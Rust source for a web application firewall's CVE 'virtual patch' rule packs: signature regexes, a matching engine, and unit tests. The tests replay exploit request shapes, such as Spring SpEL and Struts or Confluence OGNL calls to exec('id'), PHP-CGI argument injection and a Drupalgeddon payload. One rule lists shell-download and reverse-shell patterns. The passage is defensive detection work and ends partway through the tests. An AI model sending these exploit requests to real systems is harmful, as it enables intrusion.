//! Managed rule packs: virtual patches for known, exploited CVEs in products that sit behind a
//! WAF (Java frameworks, Atlassian, PHP apps, WordPress, Drupal, Next.js and Vite, edge appliances,
//! 1C-Bitrix, operations tools) and request tricks such as URL-override headers.
//!
//! Each signature names a CVE and matches the exploit's distinctive request shape (an endpoint
//! plus the parameter, header or encoding the exploit needs), so a pack can stay on in front of
//! applications that are not affected: an ordinary request to that product does not match.
//! Packs are off unless listed in `[detect] packs` (or switched on in the console); single
//! signatures go off through `disabled_rules` like any other rule id.

use crate::core::{Category, Finding, Location, ReqView};
use crate::detect::extract::{Collected, Kind, Source};
use crate::detect::rules::{CRITICAL, ERROR};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::sync::Arc;

/// One pack: name and what it covers.
pub struct PackDef {
    pub name: &'static str,
    pub description: &'static str,
}

pub const PACKS: &[PackDef] = &[
    PackDef {
        name: "java",
        description: "Spring, Struts and other Java frameworks",
    },
    PackDef {
        name: "atlassian",
        description: "Confluence and other Atlassian products",
    },
    PackDef {
        name: "php",
        description: "PHP runtime and frameworks (Laravel, ThinkPHP, PHPUnit)",
    },
    PackDef {
        name: "wordpress",
        description: "WordPress core and widely exploited plugins",
    },
    PackDef {
        name: "drupal",
        description: "Drupal core",
    },
    PackDef {
        name: "nodejs",
        description: "React Server Components, Next.js, Vite and Node.js frameworks",
    },
    PackDef {
        name: "edge",
        description: "VPN gateways and appliances (Citrix, Fortinet, F5, Ivanti, Palo Alto, VMware, MOVEit, Exchange)",
    },
    PackDef {
        name: "apache",
        description: "Apache HTTP Server",
    },
    PackDef {
        name: "dotnet",
        description: "ASP.NET on .NET Framework and IIS",
    },
    PackDef {
        name: "sharepoint",
        description: "SharePoint Server on premises",
    },
    PackDef {
        name: "python",
        description: "Python AI and data stacks (Langflow, Ray, MLflow) and the Werkzeug debugger",
    },
    PackDef {
        name: "bitrix",
        description: "1C-Bitrix and Bitrix24",
    },
    PackDef {
        name: "devops",
        description: "Operations tools behind the edge (Grafana, GeoServer, Spring Boot Actuator)",
    },
    PackDef {
        name: "web",
        description: "Generic request tricks: URL-override headers that bypass path rules",
    },
];

/// A signature. Every condition that is set must match; regexes are case-insensitive.
pub struct Sig {
    pub id: &'static str,
    pub pack: &'static str,
    pub cve: &'static str,
    pub category: Category,
    pub score: u32,
    pub description: &'static str,
    /// HTTP method.
    pub method: Option<&'static str>,
    /// Path, raw (percent-encoded) or decoded once.
    pub path: Option<&'static str>,
    /// Raw query string.
    pub query: Option<&'static str>,
    /// Name of any query, form, JSON or multipart parameter.
    pub param_name: Option<&'static str>,
    /// Value of any query, form, JSON, multipart or raw-body parameter.
    pub param_value: Option<&'static str>,
    /// (header name, value regex); an empty regex means the header is present.
    pub header: Option<(&'static str, &'static str)>,
}

const fn sig(
    id: &'static str,
    pack: &'static str,
    cve: &'static str,
    category: Category,
    description: &'static str,
) -> Sig {
    Sig {
        id,
        pack,
        cve,
        category,
        score: CRITICAL,
        description,
        method: None,
        path: None,
        query: None,
        param_name: None,
        param_value: None,
        header: None,
    }
}

pub const SIGS: &[Sig] = &[
    // ------------------------------------------------------------------ java
    Sig {
        param_name: Some(r"^class\.module\.classloader\.|^class\[module\]"),
        ..sig(
            "vp-java-001",
            "java",
            "CVE-2022-22965",
            Category::Rce,
            "Spring4Shell: data binding to class.module.classLoader",
        )
    },
    Sig {
        header: Some(("spring.cloud.function.routing-expression", "")),
        ..sig(
            "vp-java-002",
            "java",
            "CVE-2022-22963",
            Category::Rce,
            "Spring Cloud Function: SpEL in the routing-expression header",
        )
    },
    Sig {
        header: Some(("content-type", r"[%$]\{")),
        ..sig(
            "vp-java-003",
            "java",
            "CVE-2017-5638",
            Category::Rce,
            "Struts 2 Jakarta multipart: OGNL expression in Content-Type",
        )
    },
    Sig {
        path: Some(r"/actuator/gateway/routes"),
        param_value: Some(r"#\{"),
        ..sig(
            "vp-java-004",
            "java",
            "CVE-2022-22947",
            Category::Rce,
            "Spring Cloud Gateway: SpEL in an actuator route definition",
        )
    },
    Sig {
        path: Some(r"\.action$"),
        param_value: Some(r"%\{.*[(#@]|\$\{.*[(#@]"),
        ..sig(
            "vp-java-005",
            "java",
            "",
            Category::Rce,
            "Struts 2: OGNL expression in a parameter of an .action endpoint (S2-0xx family)",
        )
    },
    Sig {
        path: Some(
            r"/actuator/(heapdump|threaddump|env|jolokia|logfile|configprops|mappings)(/|$)",
        ),
        ..sig(
            "vp-java-006",
            "java",
            "",
            Category::Lfi,
            "Spring Boot Actuator: heap dump, environment or Jolokia from outside (secrets, sessions)",
        )
    },
    // ------------------------------------------------------------------ atlassian
    Sig {
        path: Some(r"\$\{[^}]*\}"),
        ..sig(
            "vp-atl-001",
            "atlassian",
            "CVE-2022-26134",
            Category::Rce,
            "Confluence: OGNL expression in the URL path",
        )
    },
    Sig {
        param_name: Some(r"bootstrapstatusprovider\.applicationconfig\.setupcomplete"),
        ..sig(
            "vp-atl-002",
            "atlassian",
            "CVE-2023-22515",
            Category::Protocol,
            "Confluence: setup flag reset through bootstrapStatusProvider (admin takeover)",
        )
    },
    Sig {
        path: Some(r"/pages/(createpage-entervariables|doenterpagevariables)\.action"),
        param_value: Some(r"#\{|\\u0027|%\{"),
        ..sig(
            "vp-atl-003",
            "atlassian",
            "CVE-2021-26084",
            Category::Rce,
            "Confluence: OGNL injection in page-variables actions",
        )
    },
    Sig {
        path: Some(r"/template/aui/text-inline\.vm"),
        param_value: Some(r"#request|\$\{|@org\.apache"),
        ..sig(
            "vp-atl-004",
            "atlassian",
            "CVE-2023-22527",
            Category::Ssti,
            "Confluence: template injection in text-inline.vm",
        )
    },
    // ------------------------------------------------------------------ php
    Sig {
        path: Some(r"/vendor/phpunit/phpunit/src/util/php/eval-stdin\.php"),
        ..sig(
            "vp-php-001",
            "php",
            "CVE-2017-9841",
            Category::Rce,
            "PHPUnit eval-stdin.php remote code execution",
        )
    },
    Sig {
        param_value: Some(r"\\think\\(app|container|request)|invokefunction&|call_user_func_array"),
        query: Some(r"(^|&)s="),
        ..sig(
            "vp-php-002",
            "php",
            "",
            Category::Rce,
            "ThinkPHP 5.x: invokefunction route injection",
        )
    },
    Sig {
        path: Some(r"/_ignition/execute-solution"),
        ..sig(
            "vp-php-003",
            "php",
            "CVE-2021-3129",
            Category::Rce,
            "Laravel Ignition: execute-solution debug endpoint",
        )
    },
    Sig {
        path: Some(r"/_fragment$"),
        query: Some(r"(^|&)_path="),
        ..sig(
            "vp-php-005",
            "php",
            "",
            Category::Rce,
            "Symfony _fragment with a signed _path (code execution once the app secret leaks)",
        )
    },
    Sig {
        query: Some(r"(^|&)%ad[a-z]"),
        ..sig(
            "vp-php-004",
            "php",
            "CVE-2024-4577",
            Category::Rce,
            "PHP-CGI: argument injection with a soft hyphen (%AD)",
        )
    },
    // ------------------------------------------------------------------ wordpress
    Sig {
        path: Some(r"/wp-content/plugins/wp-file-manager/lib/php/connector\.minimal\.php"),
        ..sig(
            "vp-wp-001",
            "wordpress",
            "CVE-2020-25213",
            Category::Rce,
            "WordPress File Manager: unauthenticated upload connector",
        )
    },
    Sig {
        path: Some(r"/xmlrpc\.php$"),
        param_value: Some(r"system\.multicall"),
        score: ERROR,
        ..sig(
            "vp-wp-002",
            "wordpress",
            "",
            Category::Protocol,
            "WordPress XML-RPC system.multicall (password guessing in bulk)",
        )
    },
    // ------------------------------------------------------------------ drupal
    Sig {
        param_name: Some(r"#(post_render|pre_render|lazy_builder|access_callback)"),
        ..sig(
            "vp-drupal-001",
            "drupal",
            "CVE-2018-7600",
            Category::Rce,
            "Drupalgeddon 2: render-array callback in a form parameter",
        )
    },
    // ------------------------------------------------------------------ nodejs
    Sig {
        header: Some(("x-middleware-subrequest", "")),
        ..sig(
            "vp-node-001",
            "nodejs",
            "CVE-2025-29927",
            Category::Protocol,
            "Next.js middleware bypass with x-middleware-subrequest",
        )
    },
    Sig {
        path: Some(r"/@fs/"),
        query: Some(r"\?|(^|&)(raw|url|inline)(&|$).*(import|raw)"),
        ..sig(
            "vp-node-002",
            "nodejs",
            "CVE-2025-30208",
            Category::Lfi,
            "Vite dev server: file read through /@fs/ with a doubled or stacked query (also CVE-2025-31125)",
        )
    },
    Sig {
        header: Some(("next-action", "")),
        param_value: Some(
            r#"\$[0-9a-z@]*:(__proto__|constructor|prototype)\b|"status"\s*:\s*"resolved_model""#,
        ),
        ..sig(
            "vp-node-003",
            "nodejs",
            "CVE-2025-55182",
            Category::Rce,
            "React2Shell: prototype reference in a React Server Components (Flight) action payload",
        )
    },
    Sig {
        path: Some(r"__vite-(browser-external|optional-peer-dep):[^?#]*[^a-z0-9@/._:?#-]"),
        ..sig(
            "vp-node-004",
            "nodejs",
            "CVE-2026-140097",
            Category::Rce,
            "Vite dev server: code injection through a virtual-module id (__vite-browser-external / __vite-optional-peer-dep)",
        )
    },
    // ------------------------------------------------------------------ dotnet
    Sig {
        path: Some(
            r"\((?:[a-z]\([^)/]*\))+\)[^\n]*(\x{2028}|\x{2029}|[\x{201c}\x{201d}\x{2018}\x{2019}]|\.\.\.[/\\])|(\x{2028}|\x{2029})[^\n]*\((?:[a-z]\([^)/]*\))+\)",
        ),
        ..sig(
            "vp-dotnet-001",
            "dotnet",
            "CVE-2026-142748",
            Category::Rce,
            "NemesIIS: cookieless-session segment with a line separator, curly quote or three-dot traversal (ASP.NET runtime compilation)",
        )
    },
    Sig {
        path: Some(r"\x{2028}|\x{2029}"),
        ..sig(
            "vp-dotnet-002",
            "dotnet",
            "CVE-2026-142748",
            Category::Rce,
            "Unicode line or paragraph separator in the path (NemesIIS code injection; never in a real link)",
        )
    },
    Sig {
        header: Some(("x-nemesiis", "")),
        ..sig(
            "vp-dotnet-003",
            "dotnet",
            "CVE-2026-142748",
            Category::Scanner,
            "NemesIIS exploit kit marker header",
        )
    },
    // ------------------------------------------------------------------ sharepoint
    Sig {
        method: Some("POST"),
        path: Some(r"/_layouts/1[56]/toolpane\.aspx"),
        header: Some(("referer", r"/_layouts/(1[56]/)?signout\.aspx")),
        ..sig(
            "vp-sp-001",
            "sharepoint",
            "CVE-2025-53770",
            Category::Rce,
            "ToolShell: ToolPane.aspx posted with a SignOut.aspx referer (authentication bypass to deserialization)",
        )
    },
    Sig {
        path: Some(r"/_layouts/1[56]/spinstall[0-9]*\.aspx"),
        ..sig(
            "vp-sp-002",
            "sharepoint",
            "CVE-2025-53770",
            Category::Rce,
            "ToolShell web shell (spinstall0.aspx) that reads the machine keys",
        )
    },
    Sig {
        method: Some("POST"),
        path: Some(r"/_(trust|windows)/(default\.aspx)?$"),
        param_value: Some(r"AAEAAAD/{5}|SecurityContextToken"),
        ..sig(
            "vp-sp-003",
            "sharepoint",
            "CVE-2026-50522",
            Category::Rce,
            "SharePoint sign-in endpoint posted a serialized .NET object or a SecurityContextToken (machine-key theft)",
        )
    },
    // ------------------------------------------------------------------ python
    Sig {
        method: Some("POST"),
        path: Some(r"/api/v1/validate/code"),
        param_value: Some(
            r"@\s*(exec|eval|__import__)\b|\b(exec|eval|__import__|os\.system|os\.popen|subprocess\.\w+)\s*\(",
        ),
        ..sig(
            "vp-py-001",
            "python",
            "CVE-2025-3248",
            Category::Rce,
            "Langflow: code executed through the unauthenticated code-validation endpoint",
        )
    },
    Sig {
        method: Some("POST"),
        path: Some(r"/api/(v1/)?jobs/?$"),
        param_name: Some(r"^entrypoint$"),
        param_value: Some(
            r"\b(curl|wget|nc|ncat)\s|\b(bash|sh|python3?|perl)\s+-[ce]\b|\|\s*(ba)?sh\b|base64\s+-d|/dev/tcp/|xmrig|chmod\s+\+x",
        ),
        ..sig(
            "vp-py-002",
            "python",
            "CVE-2023-48022",
            Category::Rce,
            "ShadowRay: shell command submitted as a Ray job entrypoint (the Jobs API has no authentication)",
        )
    },
    Sig {
        // `cmd=resource` is the console fetching its own CSS and JS; anything else is code.
        query: Some(
            r"(^|&)__debugger__=yes&(.*&)?cmd=([^r&]|r[^e&])|(^|&)cmd=([^r&]|r[^e&])[^&]*&(.*&)?__debugger__=yes",
        ),
        ..sig(
            "vp-py-003",
            "python",
            "",
            Category::Rce,
            "Werkzeug / Flask debugger console reached from outside (runs Python on the server)",
        )
    },
    Sig {
        method: Some("POST"),
        path: Some(r"/(ajax-)?api/2\.0/mlflow/model-versions/create"),
        param_value: Some(r"^\s*(file|local)://|^\s*/|\.\./"),
        ..sig(
            "vp-py-004",
            "python",
            "CVE-2023-1177",
            Category::Lfi,
            "MLflow: model version sourced from a server path, to read local files through get-artifact",
        )
    },
    // ------------------------------------------------------------------ edge
    Sig {
        path: Some(r"/vpns?/(\.\.|%2e%2e)/"),
        ..sig(
            "vp-edge-001",
            "edge",
            "CVE-2019-19781",
            Category::Lfi,
            "Citrix ADC: path traversal to /vpns/",
        )
    },
    Sig {
        path: Some(r"/remote/fgt_lang"),
        query: Some(r"lang=[^&]*(\.\.|%2e%2e)"),
        ..sig(
            "vp-edge-002",
            "edge",
            "CVE-2018-13379",
            Category::Lfi,
            "FortiOS SSL VPN: path traversal in fgt_lang",
        )
    },
    Sig {
        path: Some(r"^/api/v2/cmdb/system/admin"),
        header: Some(("user-agent", r"^report runner$")),
        ..sig(
            "vp-edge-003",
            "edge",
            "CVE-2022-40684",
            Category::Protocol,
            "FortiOS: authentication bypass as Report Runner",
        )
    },
    Sig {
        path: Some(r"^/mgmt/tm/util/bash"),
        ..sig(
            "vp-edge-004",
            "edge",
            "CVE-2022-1388",
            Category::Rce,
            "F5 BIG-IP iControl REST: bash endpoint (auth bypass to RCE)",
        )
    },
    Sig {
        path: Some(r"/api/v1/(totp/user-backup-code|cav/client/status)/(\.\.|%2e%2e)/"),
        ..sig(
            "vp-edge-005",
            "edge",
            "CVE-2023-46805",
            Category::Lfi,
            "Ivanti Connect Secure: authentication bypass by path traversal",
        )
    },
    Sig {
        header: Some(("cookie", r"(^|;\s*)sessid=[^;]*(\.\./|%2e%2e)")),
        ..sig(
            "vp-edge-006",
            "edge",
            "CVE-2024-3400",
            Category::Rce,
            "PAN-OS GlobalProtect: path traversal in the SESSID cookie",
        )
    },
    Sig {
        path: Some(r"^/ui/vropspluginui/rest/services/(uploadova|getstatus)"),
        ..sig(
            "vp-edge-007",
            "edge",
            "CVE-2021-21972",
            Category::Rce,
            "VMware vCenter: unauthenticated vROps plugin upload",
        )
    },
    Sig {
        path: Some(r"/catalog-portal/ui/oauth/verify"),
        param_value: Some(r"\$\{|freemarker"),
        ..sig(
            "vp-edge-008",
            "edge",
            "CVE-2022-22954",
            Category::Ssti,
            "VMware Workspace ONE Access: template injection in deviceUdid",
        )
    },
    Sig {
        path: Some(r"/moveitisapi/moveitisapi\.dll"),
        header: Some((
            "x-silock-transaction",
            r"folder_add_by_path|session_setvars",
        )),
        ..sig(
            "vp-edge-009",
            "edge",
            "CVE-2023-34362",
            Category::Sqli,
            "MOVEit Transfer: session injection through moveitisapi.dll",
        )
    },
    Sig {
        path: Some(r"^/autodiscover/autodiscover\.json"),
        query: Some(r"(/mapi/|/powershell|/ews/)"),
        ..sig(
            "vp-edge-010",
            "edge",
            "CVE-2021-34473",
            Category::Ssrf,
            "Exchange ProxyShell: autodiscover path confusion",
        )
    },
    Sig {
        header: Some(("cookie", r"(^|;\s*)x-(anonresource-backend|beresource)=")),
        ..sig(
            "vp-edge-011",
            "edge",
            "CVE-2021-26855",
            Category::Ssrf,
            "Exchange ProxyLogon: backend-routing cookie",
        )
    },
    // ------------------------------------------------------------------ apache
    Sig {
        path: Some(r"/(cgi-bin|icons)/.*(\.%2e/|%2e%2e/|%%32%65|\.%%32%65)"),
        ..sig(
            "vp-apache-001",
            "apache",
            "CVE-2021-41773",
            Category::Lfi,
            "Apache 2.4.49/2.4.50: encoded path traversal",
        )
    },
    Sig {
        query: Some(r"unix:[^|&]*\|"),
        ..sig(
            "vp-apache-002",
            "apache",
            "CVE-2021-40438",
            Category::Ssrf,
            "Apache mod_proxy: unix-socket SSRF",
        )
    },
    // ------------------------------------------------------------------ bitrix
    Sig {
        path: Some(r"/bitrix/tools/vote/uf\.php"),
        param_name: Some(r"^attachId\[(ENTITY_ID|ENTITY_TYPE)\]"),
        ..sig(
            "vp-bitrix-001",
            "bitrix",
            "CVE-2022-27228",
            Category::Rce,
            "1C-Bitrix vote module: object injection through attachId (unauthenticated RCE)",
        )
    },
    Sig {
        path: Some(r"^/(bitrix/admin/)?(restore|bitrixsetup)\.php$"),
        ..sig(
            "vp-bitrix-002",
            "bitrix",
            "",
            Category::Rce,
            "1C-Bitrix restore or setup script reachable (lets anyone install over the site)",
        )
    },
    Sig {
        path: Some(r"/bitrix/(modules|php_interface|backup|managed_cache|stack_cache)/"),
        ..sig(
            "vp-bitrix-003",
            "bitrix",
            "",
            Category::Lfi,
            "1C-Bitrix internal directory requested from outside (source, settings, backups)",
        )
    },
    // ------------------------------------------------------------------ devops
    Sig {
        path: Some(r"/public/plugins/[^/]+/(\.\.|%2e%2e|\.%2e|%2e\.)"),
        ..sig(
            "vp-devops-001",
            "devops",
            "CVE-2021-43798",
            Category::Lfi,
            "Grafana: path traversal through a plugin's public directory",
        )
    },
    Sig {
        path: Some(r"/geoserver/"),
        param_value: Some(r"\b(exec|getruntime|processbuilder)\s*\("),
        ..sig(
            "vp-devops-002",
            "devops",
            "CVE-2024-36401",
            Category::Rce,
            "GeoServer: code in an OGC property name (valueReference, propertyName)",
        )
    },
    // ------------------------------------------------------------------ web
    Sig {
        header: Some(("x-original-url", "")),
        ..sig(
            "vp-web-001",
            "web",
            "",
            Category::Protocol,
            "X-Original-URL header: rewrites the URL behind path-based access rules",
        )
    },
    Sig {
        header: Some(("x-rewrite-url", "")),
        ..sig(
            "vp-web-002",
            "web",
            "",
            Category::Protocol,
            "X-Rewrite-URL header: rewrites the URL behind path-based access rules",
        )
    },
];

/// A signature as data: a built-in one converted, or one from a signed rule bundle
/// (`crate::detect::bundle`). Same conditions and meaning as [`Sig`].
#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields)]
pub struct SigDef {
    pub id: String,
    pub pack: String,
    #[serde(default)]
    pub cve: String,
    pub category: Category,
    #[serde(default = "default_score")]
    pub score: u32,
    pub description: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub method: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub query: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub param_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub param_value: Option<String>,
    /// (header name, value regex); an empty regex means the header is present.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub header: Option<(String, String)>,
}

fn default_score() -> u32 {
    CRITICAL
}

impl From<&Sig> for SigDef {
    fn from(s: &Sig) -> Self {
        Self {
            id: s.id.into(),
            pack: s.pack.into(),
            cve: s.cve.into(),
            category: s.category,
            score: s.score,
            description: s.description.into(),
            method: s.method.map(Into::into),
            path: s.path.map(Into::into),
            query: s.query.map(Into::into),
            param_name: s.param_name.map(Into::into),
            param_value: s.param_value.map(Into::into),
            header: s.header.map(|(n, v)| (n.into(), v.into())),
        }
    }
}

/// Every signature: the built-in ones, then `extra` (from rule bundles).
pub fn all_sigs(extra: &[Arc<SigDef>]) -> Vec<Arc<SigDef>> {
    SIGS.iter()
        .map(|s| Arc::new(SigDef::from(s)))
        .chain(extra.iter().cloned())
        .collect()
}

/// One signature with its regexes built.
pub struct Compiled {
    pub def: Arc<SigDef>,
    method: Option<String>,
    path: Option<Regex>,
    query: Option<Regex>,
    param_name: Option<Regex>,
    param_value: Option<Regex>,
    header: Option<(String, Option<Regex>)>,
}

fn ci(p: &str) -> Result<Regex, regex::Error> {
    Regex::new(&format!("(?i){}", p.replace(r"\b", r"(?-u:\b)")))
}

/// Whether `pack` is on: listed by name, or `all` is listed.
pub fn pack_on(enabled: &[String], pack: &str) -> bool {
    enabled
        .iter()
        .any(|p| p.eq_ignore_ascii_case(pack) || p.eq_ignore_ascii_case("all"))
}

/// The enabled signatures with one prefilter over every path condition: a request is matched
/// against all of them in one pass, and only the signatures whose path matched (or that have no
/// path condition) are evaluated further.
pub struct Packs {
    sigs: Vec<Compiled>,
    /// Path regexes of `sigs` with a path condition, and their index in `sigs`.
    paths: Option<(regex::RegexSet, Vec<usize>)>,
}

impl Packs {
    pub fn new(enabled: &[String], disabled: &[String]) -> Self {
        Self::with_extra(enabled, disabled, &[])
    }

    /// Built-in signatures plus `extra` ones (rule bundles), for the enabled packs.
    pub fn with_extra(enabled: &[String], disabled: &[String], extra: &[Arc<SigDef>]) -> Self {
        let sigs = compile(enabled, disabled, extra);
        let (pats, idx): (Vec<String>, Vec<usize>) = sigs
            .iter()
            .enumerate()
            .filter_map(|(i, c)| c.def.path.as_ref().map(|p| (format!("(?i){p}"), i)))
            .unzip();
        let paths = (!pats.is_empty())
            .then(|| regex::RegexSet::new(&pats).ok().map(|s| (s, idx)))
            .flatten();
        Self { sigs, paths }
    }

    pub fn is_empty(&self) -> bool {
        self.sigs.is_empty()
    }

    pub fn ids(&self) -> impl Iterator<Item = &str> + '_ {
        self.sigs.iter().map(|c| c.def.id.as_str())
    }

    /// Findings of every signature that matches.
    pub fn check(&self, req: &ReqView, decoded_path: &str, c: &Collected) -> Vec<Finding> {
        let mut path_hit = vec![false; self.sigs.len()];
        if let Some((set, idx)) = &self.paths {
            for m in set
                .matches(req.path)
                .into_iter()
                .chain(set.matches(decoded_path))
            {
                path_hit[idx[m]] = true;
            }
        }
        self.sigs
            .iter()
            .enumerate()
            .filter(|(i, s)| s.path.is_none() || path_hit[*i])
            .filter_map(|(_, s)| s.check(req, decoded_path, c))
            .collect()
    }
}

/// Build one signature's regexes; an error names the condition (bundle validation).
pub fn compile_one(s: &Arc<SigDef>) -> Result<Compiled, String> {
    let re = |what: &str, p: &Option<String>| {
        p.as_deref()
            .map(ci)
            .transpose()
            .map_err(|e| format!("{} {what}: {e}", s.id))
    };
    Ok(Compiled {
        def: s.clone(),
        method: s.method.as_deref().map(str::to_ascii_uppercase),
        path: re("path", &s.path)?,
        query: re("query", &s.query)?,
        param_name: re("param_name", &s.param_name)?,
        param_value: re("param_value", &s.param_value)?,
        header: match &s.header {
            Some((n, r)) => Some((
                n.to_ascii_lowercase(),
                if r.is_empty() {
                    None
                } else {
                    Some(ci(r).map_err(|e| format!("{} header: {e}", s.id))?)
                },
            )),
            None => None,
        },
    })
}

/// The signatures of the enabled packs, minus `disabled` ids.
pub fn compile(enabled: &[String], disabled: &[String], extra: &[Arc<SigDef>]) -> Vec<Compiled> {
    all_sigs(extra)
        .iter()
        .filter(|s| pack_on(enabled, &s.pack))
        .filter(|s| !disabled.iter().any(|d| d.eq_ignore_ascii_case(&s.id)))
        // Built-in regexes are tested; bundle ones were checked when the bundle was loaded.
        .filter_map(|s| compile_one(s).ok())
        .collect()
}

fn param_source(s: Source) -> bool {
    matches!(
        s,
        Source::Query | Source::Body | Source::Form | Source::Json | Source::Cookie
    )
}

impl Compiled {
    /// The finding, when every condition holds. The location is the most specific condition.
    pub fn check(&self, req: &ReqView, decoded_path: &str, c: &Collected) -> Option<Finding> {
        if let Some(m) = &self.method
            && req.method.as_str() != m
        {
            return None;
        }
        let mut at: Option<(Location, String)> = None;
        if let Some(r) = &self.path {
            let hit = if r.is_match(req.path) {
                req.path
            } else if r.is_match(decoded_path) {
                decoded_path
            } else {
                return None;
            };
            at = Some((Location::Path, hit.to_string()));
        }
        if let Some(r) = &self.query {
            if !r.is_match(req.query) {
                return None;
            }
            at = Some((Location::Query(String::new()), req.query.to_string()));
        }
        if let Some((name, r)) = &self.header {
            let v = req
                .headers
                .get_all(name.as_str())
                .iter()
                .filter_map(|v| v.to_str().ok())
                .find(|v| r.as_ref().is_none_or(|r| r.is_match(v)))?;
            at = Some((Location::Header(name.clone()), v.to_string()));
        }
        if let Some(r) = &self.param_name {
            let it = c.items.iter().find(|i| {
                param_source(i.source)
                    && match i.kind {
                        Kind::Key => r.is_match(&i.value),
                        _ => r.is_match(&i.name),
                    }
            })?;
            let n = if it.kind == Kind::Key {
                &it.value
            } else {
                &it.name
            };
            at = Some((it.location(), n.to_string()));
        }
        if let Some(r) = &self.param_value {
            let it = c.items.iter().find(|i| {
                param_source(i.source)
                    && matches!(i.kind, Kind::Value | Kind::Xml)
                    && r.is_match(&i.value)
            })?;
            at = Some((it.location(), it.value.to_string()));
        }
        let (location, evidence) = at?;
        let d = &self.def;
        let message = if d.cve.is_empty() {
            format!("Virtual patch: {}", d.description)
        } else {
            format!("Virtual patch {}: {}", d.cve, d.description)
        };
        Some(Finding {
            rule_id: d.id.to_string(),
            category: d.category,
            score: d.score,
            location,
            evidence: crate::core::truncate(&evidence, 120),
            message,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detect::{DetectConfig, Engine};

    fn engine(packs: &[&str]) -> Engine {
        Engine::new(&DetectConfig {
            packs: packs.iter().map(|s| s.to_string()).collect(),
            ..Default::default()
        })
    }

    /// Pack rule ids that fire for this request.
    fn hits(
        e: &Engine,
        method: &str,
        uri: &str,
        headers: &[(&str, &str)],
        body: &str,
    ) -> Vec<String> {
        let m: http::Method = method.parse().unwrap();
        let u: http::Uri = uri.parse().unwrap();
        let mut h = http::HeaderMap::new();
        h.insert("host", "app.example.com".parse().unwrap());
        for (k, v) in headers {
            let name = http::header::HeaderName::from_bytes(k.as_bytes()).unwrap();
            if name == http::header::HOST {
                h.insert(name, v.parse().unwrap());
            } else {
                h.append(name, v.parse().unwrap());
            }
        }
        let req = ReqView {
            client_ip: "203.0.113.7".parse().unwrap(),
            method: &m,
            uri: &u,
            path: u.path(),
            query: u.query().unwrap_or(""),
            headers: &h,
            body: body.as_bytes(),
            body_truncated: false,
            tls: None,
        };
        e.inspect(&req)
            .into_iter()
            .map(|f| f.rule_id)
            .filter(|id| id.starts_with("vp-"))
            .collect()
    }

    const FORM: (&str, &str) = ("content-type", "application/x-www-form-urlencoded");
    /// (rule id, method, uri, headers, body)
    type Case<'a> = (&'a str, &'a str, &'a str, &'a [(&'a str, &'a str)], &'a str);
    /// (method, uri, headers, body)
    type Benign<'a> = (&'a str, &'a str, &'a [(&'a str, &'a str)], &'a str);

    #[test]
    fn every_signature_compiles_and_has_a_known_pack() {
        let all = compile(&["all".into()], &[], &[]);
        assert_eq!(all.len(), SIGS.len());
        for s in SIGS {
            assert!(PACKS.iter().any(|p| p.name == s.pack), "{}", s.id);
            assert!(
                SIGS.iter().filter(|x| x.id == s.id).count() == 1,
                "{}",
                s.id
            );
        }
        assert!(compile(&[], &[], &[]).is_empty());
        assert_eq!(
            compile(&["java".into()], &["vp-java-001".into()], &[]).len(),
            SIGS.iter().filter(|s| s.pack == "java").count() - 1
        );
    }

    #[test]
    fn exploits_match_and_ordinary_requests_do_not() {
        let e = engine(&["all"]);
        let cases: &[Case] = &[
            (
                "vp-java-001",
                "POST",
                "/index",
                &[FORM],
                "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x",
            ),
            (
                "vp-java-002",
                "POST",
                "/functionRouter",
                &[(
                    "spring.cloud.function.routing-expression",
                    "T(java.lang.Runtime).getRuntime().exec(\"id\")",
                )],
                "x",
            ),
            (
                "vp-java-003",
                "POST",
                "/upload.action",
                &[("content-type", "%{(#_='multipart/form-data').(#cmd='id')}")],
                "",
            ),
            (
                "vp-java-004",
                "POST",
                "/actuator/gateway/routes/x",
                &[("content-type", "application/json")],
                r##"{"id":"x","filters":[{"name":"AddResponseHeader","args":{"value":"#{new String(T(java.lang.Runtime).getRuntime().exec('id'))}"}}]}"##,
            ),
            (
                "vp-java-005",
                "GET",
                "/login.action?redirect=%25%7B%28%23a%3D1%29%7D",
                &[],
                "",
            ),
            (
                "vp-atl-001",
                "GET",
                "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/",
                &[],
                "",
            ),
            (
                "vp-atl-002",
                "GET",
                "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false",
                &[],
                "",
            ),
            (
                "vp-atl-003",
                "POST",
                "/pages/createpage-entervariables.action",
                &[FORM],
                "queryString=%5Cu0027%2B%23%7B7*7%7D%2B%5Cu0027",
            ),
            (
                "vp-atl-004",
                "POST",
                "/template/aui/text-inline.vm",
                &[FORM],
                "label=%5Cu0027%2B%23request.get(%5Cu0027.KEY_velocity.struts2.context%5Cu0027)",
            ),
            (
                "vp-php-001",
                "POST",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                &[],
                "<?php echo md5(1); ?>",
            ),
            (
                "vp-php-002",
                "GET",
                "/index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=1",
                &[],
                "",
            ),
            (
                "vp-php-003",
                "POST",
                "/_ignition/execute-solution",
                &[("content-type", "application/json")],
                "{}",
            ),
            (
                "vp-php-004",
                "POST",
                "/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input",
                &[],
                "<?php phpinfo(); ?>",
            ),
            (
                "vp-wp-001",
                "POST",
                "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
                &[],
                "cmd=upload",
            ),
            (
                "vp-wp-002",
                "POST",
                "/xmlrpc.php",
                &[("content-type", "text/xml")],
                "<?xml version=\"1.0\"?><methodCall><methodName>system.multicall</methodName></methodCall>",
            ),
            (
                "vp-drupal-001",
                "POST",
                "/user/register?element_parents=account/mail/%23value&ajax_form=1",
                &[FORM],
                "form_id=user_register_form&mail[%23post_render][]=exec&mail[%23type]=markup&mail[%23markup]=id",
            ),
            (
                "vp-node-001",
                "GET",
